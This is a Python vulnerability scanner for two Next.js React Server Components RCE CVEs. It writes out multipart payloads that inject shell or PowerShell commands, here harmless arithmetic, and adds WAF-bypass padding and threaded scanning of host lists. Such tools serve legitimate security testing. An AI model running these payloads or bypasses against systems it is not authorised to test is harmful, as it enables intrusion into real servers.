#!/usr/bin/env python3
"""
react2shell-scanner - CVE-2025-55182 & CVE-2025-66478 Detection Tool

A command-line tool for detecting RCE vulnerabilities in Next.js applications
using React Server Components.

Based on: https://github.com/assetnote/react2shell-scanner
"""

import argparse
import json
import random
import string
import sys
import os
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin
from typing import Optional, Dict, List, Tuple, Any
from datetime import datetime

import requests
from requests.exceptions import RequestException
from tqdm import tqdm

# Disable SSL warnings when using -k flag
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ANSI color codes
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    RESET = '\033[0m'

# Global flag for color output
USE_COLORS = True

def colorize(text: str, color: str) -> str:
    """Apply color to text if colors are enabled."""
    if USE_COLORS:
        return f"{color}{text}{Colors.RESET}"
    return text

def generate_boundary() -> str:
    """Generate a random multipart boundary."""
    return ''.join(random.choices(string.ascii_letters + string.digits, k=24))

def generate_junk_data(size_kb: int) -> bytes:
    """Generate random junk data for WAF bypass."""
    return os.urandom(size_kb * 1024)

def build_rce_payload(boundary: str, windows: bool = False) -> bytes:
    """Build the RCE multipart payload."""
    if windows:
        # PowerShell payload for Windows
        cmd = 'powershell -c "41*271"'
    else:
        # Unix shell payload
        cmd = 'echo $((41*271))'
    
    # RSC action payload that triggers code execution
    # The payload exploits the React Server Components action handling
    payload = f'''--{boundary}\r
Content-Disposition: form-data; name="1_$ACTION_ID_"\r
\r
\r
--{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
["$@1",["$undefined",{{"children":[["$","div",null,{{"children":["$","$L2",null,{{}}]}}],["$","$3",null,{{}}]]}},"$undefined"]]\r
--{boundary}\r
Content-Disposition: form-data; name="2"\r
Content-Type: text/x-component\r
\r
1:I["(action)",["server_action",null],"default"]\r
2:"$Sreact.suspense"\r
3:"$Sreact.fragment"\r
0:{{"id":"","bound":["$@1",["$undefined",{{"children":[["$","div",null,{{"children":["$","$L2",null,{{}}]}}],["$","$3",null,{{}}]]}},"$undefined"]]}}\r
--{boundary}\r
Content-Disposition: form-data; name="1_$ACTION_REF_1"\r
\r
{{"id":"rsc-action-1","name":"redirect","bound":["$@1","/login?a=`{cmd}`"]}}\r
--{boundary}--\r
'''
    return payload.encode('utf-8')

def build_vercel_bypass_payload(boundary: str, windows: bool = False) -> bytes:
    """Build payload variant for Vercel WAF bypass."""
    if windows:
        cmd = 'powershell -c "41*271"'
    else:
        cmd = 'echo $((41*271))'
    
    # Alternative structure with additional form field for Vercel WAF bypass
    payload = f'''--{boundary}\r
Content-Disposition: form-data; name="__vercel_check"\r
\r
1\r
--{boundary}\r
Content-Disposition: form-data; name="1_$ACTION_ID_"\r
\r
\r
--{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
["$@1",["$undefined",{{"children":[["$","div",null,{{"children":["$","$L2",null,{{}}]}}],["$","$3",null,{{}}]]}},"$undefined"]]\r
--{boundary}\r
Content-Disposition: form-data; name="2"\r
Content-Type: text/x-component\r
\r
1:I["(action)",["server_action",null],"default"]\r
2:"$Sreact.suspense"\r
3:"$Sreact.fragment"\r
0:{{"id":"","bound":["$@1",["$undefined",{{"children":[["$","div",null,{{"children":["$","$L2",null,{{}}]}}],["$","$3",null,{{}}]]}},"$undefined"]]}}\r
--{boundary}\r
Content-Disposition: form-data; name="1_$ACTION_REF_1"\r
\r
{{"id":"rsc-action-1","name":"redirect","bound":["$@1","/login?a=`{cmd}`"]}}\r
--{boundary}--\r
'''
    return payload.encode('utf-8')

def build_safe_check_payload(boundary: str) -> bytes:
    """Build safe check payload that uses side-channel detection."""
    # This payload triggers an error response without executing code
    payload = f'''--{boundary}\r
Content-Disposition: form-data; name="1_$ACTION_ID_"\r
\r
invalid_action_id_for_detection\r
--{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
["$@1",["$undefined",{{"children":[]}},"$undefined"]]\r
--{boundary}--\r
'''
    return payload.encode('utf-8')

def check_vulnerable_response(response: requests.Response, safe_check: bool = False) -> Tuple[bool, str]:
    """Check if the response indicates vulnerability."""
    if safe_check:
        # Safe check looks for 500 status with specific error digest
        if response.status_code == 500:
            content = response.text.lower()
            if 'digest' in content or 'error' in content:
                return True, "Side-channel detection: Error digest found"
        return False, ""
    else:
        # RCE check looks for the math result in X-Action-Redirect header
        redirect_header = response.headers.get('X-Action-Redirect', '')
        if '11111' in redirect_header:
            return True, f"RCE confirmed: X-Action-Redirect = {redirect_header}"
        
        # Also check response body
        if '11111' in response.text:
            return True, "RCE confirmed: Result found in response body"
        
        return False, ""

def scan_url(
    url: str,
    session: requests.Session,
    timeout: int,
    safe_check: bool = False,
    windows: bool = False,
    waf_bypass: bool = False,
    waf_bypass_size: int = 128,
    vercel_waf_bypass: bool = False,
    custom_headers: Optional[Dict[str, str]] = None,
    verbose: bool = False,
    follow_redirects: bool = True,
    _redirect_depth: int = 0
) -> Dict[str, Any]:
    """Scan a single URL for the vulnerability."""
    result = {
        'url': url,
        'vulnerable': False,
        'message': '',
        'status_code': None,
        'response_time': None,
        'server': None,
        'content_type': None,
        'payload_type': None,
        'request': None,
        'response': None,
        'x_action_redirect': None,
        'redirect_location': None
    }
    
    # Prevent infinite redirect loops
    if _redirect_depth > 5:
        result['message'] = 'Max redirect depth reached'
        return result
    
    try:
        parsed = urlparse(url)
        if not parsed.scheme:
            url = f"https://{url}"
            parsed = urlparse(url)
        
        boundary = generate_boundary()
        
        # Select payload based on options and track type
        if safe_check:
            payload = build_safe_check_payload(boundary)
            result['payload_type'] = 'safe-check (side-channel)'
        elif vercel_waf_bypass:
            payload = build_vercel_bypass_payload(boundary, windows)
            result['payload_type'] = f'vercel-waf-bypass ({"Windows" if windows else "Unix"})'
        else:
            payload = build_rce_payload(boundary, windows)
            result['payload_type'] = f'rce-poc ({"Windows" if windows else "Unix"})'
        
        # Prepend junk data for WAF bypass
        if waf_bypass:
            junk = generate_junk_data(waf_bypass_size)
            # Add junk as a form field
            junk_payload = f'--{boundary}\r\nContent-Disposition: form-data; name="__junk"\r\n\r\n'.encode()
            payload = junk_payload + junk + b'\r\n' + payload
            result['payload_type'] += f' + waf-bypass ({waf_bypass_size}KB junk)'
        
        headers = {
            'Content-Type': f'multipart/form-data; boundary={boundary}',
            'Accept': 'text/x-component',
            'Next-Action': 'true',
            'RSC': '1',
            'Next-Router-State-Tree': '%5B%22%22%2C%7B%7D%5D'
        }
        
        if custom_headers:
            headers.update(custom_headers)
        
        # Store request details
        result['request'] = {
            'method': 'POST',
            'url': url,
            'headers': dict(headers),
            'body_size': len(payload)
        }
        
        # Time the request
        start_time = time.time()
        response = session.post(
            url,
            data=payload,
            headers=headers,
            timeout=timeout,
            allow_redirects=False
        )
        end_time = time.time()
        
        result['response_time'] = round((end_time - start_time) * 1000, 2)  # ms
        result['status_code'] = response.status_code
        result['server'] = response.headers.get('Server', 'N/A')
        result['content_type'] = response.headers.get('Content-Type', 'N/A')
        result['x_action_redirect'] = response.headers.get('X-Action-Redirect', None)
        result['redirect_location'] = response.headers.get('Location', None)
        
        result['response'] = {
            'status_code': response.status_code,
            'headers': dict(response.headers),
            'body': response.text[:2000] if verbose else None,
            'body_length': len(response.text)
        }
        
        # Check for vulnerability
        is_vulnerable, message = check_vulnerable_response(response, safe_check)
        
        if is_vulnerable:
            result['vulnerable'] = True
            result['message'] = message
            return result
        
        # Follow same-host redirects if enabled
        if follow_redirects and response.status_code in (301, 302, 303, 307, 308):
            location = response.headers.get('Location', '')
            if location:
                redirect_url = urljoin(url, location)
                redirect_parsed = urlparse(redirect_url)
                
                # Only follow same-host redirects
                if redirect_parsed.netloc == parsed.netloc or not redirect_parsed.netloc:
                    result['message'] = f'Following redirect to {redirect_url}'
                    return scan_url(
                        redirect_url, session, timeout, safe_check, windows,
                        waf_bypass, waf_bypass_size, vercel_waf_bypass,
                        custom_headers, verbose, follow_redirects,
                        _redirect_depth + 1
                    )
        
        result['message'] = 'Not vulnerable'
        
    except RequestException as e:
        result['message'] = f'Request error: {str(e)}'
    except Exception as e:
        result['message'] = f'Error: {str(e)}'
    
    return result

def parse_headers(header_list: Optional[List[str]]) -> Dict[str, str]:
    """Parse custom headers from command line."""
    headers = {}
    if header_list:
        for h in header_list:
            if ':' in h:
                key, value = h.split(':', 1)
                headers[key.strip()] = value.strip()
    return headers

def load_hosts(filepath: str) -> List[str]:
    """Load hosts from a file."""
    hosts = []
    with open(filepath, 'r') as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith('#'):
                hosts.append(line)
    return hosts

def print_banner():
    """Print the tool banner."""
    banner = """
╔═══════════════════════════════════════════════════════════════╗
║                    react2shell-scanner                        ║
║   CVE-2025-55182 & CVE-2025-66478 Detection Tool             ║
║                                                               ║
║   Next.js RSC RCE Vulnerability Scanner                      ║
╚═══════════════════════════════════════════════════════════════╝
"""
    print(colorize(banner, Colors.CYAN))

def print_scan_config(args, timeout: int, targets_count: int):
    """Print scan configuration details."""
    print(colorize("┌─────────────────────────────────────────────────────────────┐", Colors.BLUE))
    print(colorize("│                    SCAN CONFIGURATION                       │", Colors.BLUE))
    print(colorize("├─────────────────────────────────────────────────────────────┤", Colors.BLUE))
    print(colorize(f"│  Targets:          {targets_count:<40}│", Colors.WHITE))
    print(colorize(f"│  Threads:          {args.threads:<40}│", Colors.WHITE))
    print(colorize(f"│  Timeout:          {timeout}s{' ':<38}│", Colors.WHITE))
    
    mode = "Safe Check (Side-Channel)" if args.safe_check else "RCE PoC"
    print(colorize(f"│  Detection Mode:   {mode:<40}│", Colors.WHITE))
    
    payload = "Windows (PowerShell)" if args.windows else "Unix (Shell)"
    print(colorize(f"│  Payload Type:     {payload:<40}│", Colors.WHITE))
    
    if args.waf_bypass:
        print(colorize(f"│  WAF Bypass:       Enabled ({args.waf_bypass_size}KB junk){' ':<24}│", Colors.YELLOW))
    if args.vercel_waf_bypass:
        print(colorize(f"│  Vercel Bypass:    Enabled{' ':<33}│", Colors.YELLOW))
    
    ssl_verify = "Disabled" if args.insecure else "Enabled"
    print(colorize(f"│  SSL Verification: {ssl_verify:<40}│", Colors.WHITE))
    
    print(colorize("└─────────────────────────────────────────────────────────────┘", Colors.BLUE))
    print()

def print_result_verbose(result: Dict[str, Any]):
    """Print detailed scan result for a single target."""
    url = result['url']
    vulnerable = result['vulnerable']
    
    # Status indicator
    if vulnerable:
        status_icon = colorize("🔴 VULNERABLE", Colors.RED + Colors.BOLD)
    elif 'error' in result['message'].lower():
        status_icon = colorize("⚠️  ERROR", Colors.YELLOW)
    else:
        status_icon = colorize("🟢 SAFE", Colors.GREEN)
    
    print(colorize("┌─────────────────────────────────────────────────────────────┐", Colors.MAGENTA if vulnerable else Colors.BLUE))
    print(colorize(f"│  TARGET: {url[:50]:<50}│", Colors.WHITE + Colors.BOLD))
    print(colorize("├─────────────────────────────────────────────────────────────┤", Colors.MAGENTA if vulnerable else Colors.BLUE))
    
    # Status
    print(f"│  Status:           {status_icon}{' ':<28}│")
    
    # Response details
    if result['status_code']:
        status_color = Colors.GREEN if result['status_code'] < 400 else Colors.YELLOW if result['status_code'] < 500 else Colors.RED
        print(colorize(f"│  HTTP Status:      {result['status_code']:<40}│", status_color))
    
    if result['response_time']:
        time_color = Colors.GREEN if result['response_time'] < 1000 else Colors.YELLOW if result['response_time'] < 3000 else Colors.RED
        print(colorize(f"│  Response Time:    {result['response_time']}ms{' ':<35}│", time_color))
    
    if result['server']:
        print(colorize(f"│  Server:           {result['server'][:40]:<40}│", Colors.CYAN))
    
    if result['content_type']:
        ct = result['content_type'][:40] if result['content_type'] else 'N/A'
        print(colorize(f"│  Content-Type:     {ct:<40}│", Colors.WHITE))
    
    if result['payload_type']:
        print(colorize(f"│  Payload Used:     {result['payload_type'][:40]:<40}│", Colors.WHITE))
    
    # Key headers for vulnerability detection
    if result['x_action_redirect']:
        print(colorize(f"│  X-Action-Redirect: {result['x_action_redirect'][:38]:<38}│", Colors.RED if '11111' in result['x_action_redirect'] else Colors.WHITE))
    
    if result['redirect_location']:
        print(colorize(f"│  Location:         {result['redirect_location'][:40]:<40}│", Colors.WHITE))
    
    # Response body length
    if result.get('response') and result['response'].get('body_length'):
        print(colorize(f"│  Body Length:      {result['response']['body_length']} bytes{' ':<30}│", Colors.WHITE))
    
    # Message/Details
    if result['message']:
        msg = result['message'][:55]
        print(colorize(f"│  Details:          {msg:<40}│", Colors.WHITE))
    
    print(colorize("└─────────────────────────────────────────────────────────────┘", Colors.MAGENTA if vulnerable else Colors.BLUE))
    print()

def main():
    global USE_COLORS
    
    parser = argparse.ArgumentParser(
        description='Detect CVE-2025-55182 and CVE-2025-66478 in Next.js applications'
    )
    
    # Target options
    target_group = parser.add_mutually_exclusive_group(required=True)
    target_group.add_argument('-u', '--url', help='Single URL to check')
    target_group.add_argument('-l', '--list', help='File containing hosts (one per line)')
    
    # Scan options
    parser.add_argument('-t', '--threads', type=int, default=10,
                        help='Number of concurrent threads (default: 10)')
    parser.add_argument('--timeout', type=int, default=10,
                        help='Request timeout in seconds (default: 10)')
    
    # Output options
    parser.add_argument('-o', '--output', help='Output file for results (JSON)')
    parser.add_argument('--all-results', action='store_true',
                        help='Save all results, not just vulnerable hosts')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Show response details for vulnerable hosts')
    parser.add_argument('-q', '--quiet', action='store_true',
                        help='Only output vulnerable hosts')
    parser.add_argument('--no-color', action='store_true',
                        help='Disable colored output')
    
    # Request options
    parser.add_argument('-k', '--insecure', action='store_true',
                        help='Disable SSL certificate verification')
    parser.add_argument('-H', '--header', action='append',
                        help='Custom header (can be used multiple times)')
    
    # Detection modes
    parser.add_argument('--safe-check', action='store_true',
                        help='Use safe side-channel detection instead of RCE PoC')
    parser.add_argument('--windows', action='store_true',
                        help='Use Windows PowerShell payload instead of Unix shell')
    
    # WAF bypass options
    parser.add_argument('--waf-bypass', action='store_true',
                        help='Add junk data to bypass WAF content inspection')
    parser.add_argument('--waf-bypass-size', type=int, default=128,
                        help='Size of junk data in KB (default: 128)')
    parser.add_argument('--vercel-waf-bypass', action='store_true',
                        help='Use Vercel WAF bypass payload variant')
    
    args = parser.parse_args()
    
    # Configure colors
    if args.no_color or not sys.stdout.isatty():
        USE_COLORS = False
    
    # Print banner unless quiet mode
    if not args.quiet:
        print_banner()
    
    # Adjust timeout for WAF bypass
    timeout = args.timeout
    if args.waf_bypass and args.timeout == 10:
        timeout = 20
    
    # Parse custom headers
    custom_headers = parse_headers(args.header)
    
    # Load targets
    if args.url:
        targets = [args.url]
    else:
        try:
            targets = load_hosts(args.list)
        except FileNotFoundError:
            print(colorize(f"[!] File not found: {args.list}", Colors.RED))
            sys.exit(1)
    
    if not targets:
        print(colorize("[!] No targets to scan", Colors.RED))
        sys.exit(1)
    
    # Print scan configuration
    if not args.quiet:
        print_scan_config(args, timeout, len(targets))
    
    # Create session
    session = requests.Session()
    session.verify = not args.insecure
    
    results = []
    vulnerable_count = 0
    scan_start_time = time.time()
    
    # Scan targets
    if not args.quiet:
        print(colorize(f"[*] Scan started at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", Colors.BLUE))
        print(colorize("─" * 65, Colors.BLUE))
        print()
    
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {
            executor.submit(
                scan_url,
                target,
                session,
                timeout,
                args.safe_check,
                args.windows,
                args.waf_bypass,
                args.waf_bypass_size,
                args.vercel_waf_bypass,
                custom_headers,
                args.verbose
            ): target
            for target in targets
        }
        
        # Progress bar for multiple targets (only if not verbose and more than 1 target)
        if len(targets) > 1 and not args.quiet and not args.verbose:
            futures_iter = tqdm(as_completed(futures), total=len(targets), 
                               desc="Scanning", unit="host")
        else:
            futures_iter = as_completed(futures)
        
        for future in futures_iter:
            try:
                result = future.result()
                results.append(result)
                
                if result['vulnerable']:
                    vulnerable_count += 1
                
                # Always print verbose output unless quiet mode
                if not args.quiet:
                    print_result_verbose(result)
                    
            except Exception as e:
                if not args.quiet:
                    print(colorize(f"[!] Error scanning {futures[future]}: {e}", Colors.RED))
    
    scan_end_time = time.time()
    total_scan_time = round(scan_end_time - scan_start_time, 2)
    
    # Print summary
    if not args.quiet:
        print(colorize("═" * 65, Colors.CYAN))
        print(colorize("                         SCAN SUMMARY                          ", Colors.CYAN + Colors.BOLD))
        print(colorize("═" * 65, Colors.CYAN))
        print(colorize(f"  Total Targets:     {len(targets)}", Colors.WHITE))
        print(colorize(f"  Vulnerable:        {vulnerable_count}", Colors.RED if vulnerable_count > 0 else Colors.GREEN))
        print(colorize(f"  Safe:              {len(targets) - vulnerable_count}", Colors.GREEN))
        print(colorize(f"  Total Scan Time:   {total_scan_time}s", Colors.WHITE))
        print(colorize(f"  Completed at:      {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", Colors.WHITE))
        print(colorize("═" * 65, Colors.CYAN))
        
        if vulnerable_count > 0:
            print()
            print(colorize("⚠️  VULNERABLE TARGETS FOUND:", Colors.RED + Colors.BOLD))
            for r in results:
                if r['vulnerable']:
                    print(colorize(f"    → {r['url']}", Colors.RED))
        print()
    
    # Save results
    if args.output:
        output_results = results if args.all_results else [r for r in results if r['vulnerable']]
        with open(args.output, 'w') as f:
            json.dump(output_results, f, indent=2)
        if not args.quiet:
            print(colorize(f"[*] Results saved to {args.output}", Colors.BLUE))

if __name__ == '__main__':
    main()

